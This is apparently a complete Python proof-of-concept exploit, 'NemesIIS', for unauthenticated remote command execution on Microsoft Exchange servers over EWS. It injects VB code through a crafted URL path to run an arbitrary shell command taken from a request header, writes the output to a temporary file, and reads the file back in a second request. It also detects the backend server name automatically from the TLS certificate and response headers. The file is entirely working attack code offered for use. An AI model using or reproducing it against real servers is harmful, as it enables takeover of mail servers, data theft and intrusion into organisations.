#!/usr/bin/env python3
"""NemesIIS Exchange 443/EWS two-request PoC (no authentication).

Stage 1 compiles a nested ASP.global_asax shim and runs the C header with VB
Shell, redirecting command output to a temporary file. Stage 2 reads that file
through a randomized request header and writes it to the HTTP response.

The nested classes are required on Exchange SE: they resolve the generated
ApplicationInstance property without referencing the EWS global.asax type and
its missing Microsoft.Exchange.Diagnostics dependency.
"""

import argparse
import http.client
import random
import ssl
import string
import time
import urllib.parse
import uuid

RQ = "\u201d"
LQ = "\u201c"
LS = "\u2028"
APP = "/EWS/"
TAIL = "/...%20/...%20/...%20/Owa/popout.aspx/wssecurity/x509cert"


def build_path(statement, uniq_len):
    parts = [
        RQ + ",1)",
        "#If P=0",
        "End Sub",
        "Shared Sub New",
        statement,
        "End Sub",
        "Public Class ASP",
        "Public Class global_asax",
        "Inherits HttpApplication",
        "End Class",
        "End Class",
        "Sub R(__ctrl)",
        "#Const P=1",
        "#EndIf",
        "'",
    ]
    payload = LS.join(parts)
    if len(payload) + uniq_len > 260:
        raise ValueError(f"URL segment is {len(payload) + uniq_len} chars; maximum is 260")
    uniq = "".join(random.choice(string.ascii_letters) for _ in range(uniq_len))
    return APP + urllib.parse.quote(uniq + payload, safe="") + TAIL, len(payload)


def _der_node(data, offset=0):
    """Read one DER TLV and return (tag, value, next_offset)."""
    if offset + 2 > len(data):
        raise ValueError("truncated DER value")
    tag = data[offset]
    offset += 1
    length = data[offset]
    offset += 1
    if length & 0x80:
        count = length & 0x7F
        if count == 0 or offset + count > len(data):
            raise ValueError("invalid DER length")
        length = int.from_bytes(data[offset:offset + count], "big")
        offset += count
    end = offset + length
    if end > len(data):
        raise ValueError("truncated DER content")
    return tag, data[offset:end], end


def certificate_dns_names(der):
    """Extract dNSName entries from the subjectAltName extension (2.5.29.17)."""
    san_oid = b"\x06\x03\x55\x1d\x11"
    position = der.find(san_oid)
    if position < 0:
        return []
    try:
        tag, value, offset = _der_node(der, position + len(san_oid))
        if tag == 0x01:  # optional critical BOOLEAN
            tag, value, offset = _der_node(der, offset)
        if tag != 0x04:  # extnValue OCTET STRING
            return []
        tag, names, _ = _der_node(value)
        if tag != 0x30:  # GeneralNames SEQUENCE
            return []
        result = []
        offset = 0
        while offset < len(names):
            tag, value, offset = _der_node(names, offset)
            if tag == 0x82:  # [2] dNSName, primitive IA5String
                result.append(value.decode("ascii").rstrip(".").lower())
        return result
    except (UnicodeDecodeError, ValueError):
        return []


def discover_target_server(host, port, proxy, timeout):
    """Use the TLS SAN and X-FEServer to find the backend Exchange FQDN."""
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    if proxy:
        phost, pport = proxy.rsplit(":", 1)
        conn = http.client.HTTPSConnection(phost, int(pport), timeout=timeout, context=ctx)
        conn.set_tunnel(host, port)
    else:
        conn = http.client.HTTPSConnection(host, port, timeout=timeout, context=ctx)

    try:
        conn.connect()
        der = conn.sock.getpeercert(binary_form=True)
        names = certificate_dns_names(der)
        feserver = ""
        try:
            conn.request("GET", "/owa/", headers={"User-Agent": "Mozilla/5.0"})
            response = conn.getresponse()
            feserver = response.getheader("X-FEServer", "")
            response.read()
        except (OSError, http.client.HTTPException):
            pass
    finally:
        conn.close()

    if "." in feserver and "*" not in feserver:
        return feserver.rstrip(".").lower()
    fqdns = [name for name in names if "." in name and "*" not in name]
    short_name = feserver.split(".", 1)[0].lower()
    if short_name:
        matches = [name for name in fqdns if name.split(".", 1)[0] == short_name]
        if matches:
            return matches[0]
    if fqdns:
        return fqdns[0]
    raise RuntimeError(
        "No usable FQDN found in TLS SAN/X-FEServer; specify --target-server manually. "
        f"SANs={names!r}, X-FEServer={feserver!r}"
    )


def send(host, port, path, extra_headers, target_server, proxy, timeout):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    if proxy:
        phost, pport = proxy.rsplit(":", 1)
        conn = http.client.HTTPSConnection(phost, int(pport), timeout=timeout, context=ctx)
        conn.set_tunnel(host, port)
    else:
        conn = http.client.HTTPSConnection(host, port, timeout=timeout, context=ctx)

    host_header = host if port == 443 else f"{host}:{port}"
    headers = {
        "Host": host_header,
        "User-Agent": "Mozilla/5.0",
        "Connection": "close",
        "X-TargetServer": target_server,
        "Content-Type": "text/xml; charset=utf-8",
        "Content-Length": "4",
    }
    headers.update(extra_headers)
    conn.putrequest("POST", path, skip_host=True, skip_accept_encoding=True)
    for name, value in headers.items():
        conn.putheader(name, value)
    conn.endheaders(b"<x/>")
    response = conn.getresponse()
    body = response.read().decode("utf-8", "replace")
    result = (response.status, body, response.getheaders())
    conn.close()
    return result


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--host", required=True, help="Exchange hostname or IP address")
    parser.add_argument("--port", type=int, default=443)
    parser.add_argument("--proxy", help="HTTP CONNECT proxy, for example 127.0.0.1:8083")
    parser.add_argument(
        "--target-server",
        help="Backend Exchange FQDN; auto-detected from TLS SAN/X-FEServer when omitted",
    )
    parser.add_argument("--cmd", default="whoami")
    parser.add_argument("--remote-file", help="Temporary output file on the Exchange server")
    parser.add_argument("--delay", type=float, default=2.0)
    parser.add_argument("--timeout", type=int, default=45)
    parser.add_argument("--uniq-len", type=int, default=20)
    parser.add_argument("--execute-only", action="store_true")
    args = parser.parse_args()

    target_server = args.target_server
    if not target_server:
        target_server = discover_target_server(args.host, args.port, args.proxy, args.timeout)
    print(f"[*] target server: {target_server}")

    remote_file = args.remote_file or f"C:\\Windows\\Temp\\nem443-{uuid.uuid4().hex[:12]}.txt"
    exec_statement = "Shell(HttpContext.Current.Request.Headers(" + LQ + "C" + RQ + "))"
    read_header = random.choice("FGHJKLMNPQRSTUVWXYZ")
    read_statement = (
        "Dim h=HttpContext.Current" + LS
        + "h.Response.WriteFile(h.Request.Headers("
        + LQ + read_header + RQ + "))"
    )
    command = f"cmd /c ({args.cmd}) > {remote_file} 2>&1"

    exec_path, exec_size = build_path(exec_statement, args.uniq_len)
    read_path, read_size = build_path(read_statement, 12)
    print(f"[*] execute payload: {exec_size} chars; read payload: {read_size} chars")
    print(f"[*] remote output file: {remote_file}")

    status, body, headers = send(
        args.host, args.port, exec_path, {"C": command}, target_server,
        args.proxy, args.timeout,
    )
    print(f"[*] execute status: {status}")
    if status != 200:
        print(body[:4000])
        raise SystemExit(1)
    if args.execute_only:
        return

    time.sleep(max(0, args.delay))
    status, body, headers = send(
        args.host, args.port, read_path, {read_header: remote_file}, target_server,
        args.proxy, args.timeout,
    )
    print(f"[*] read status: {status}")
    print(body)


if __name__ == "__main__":
    main()
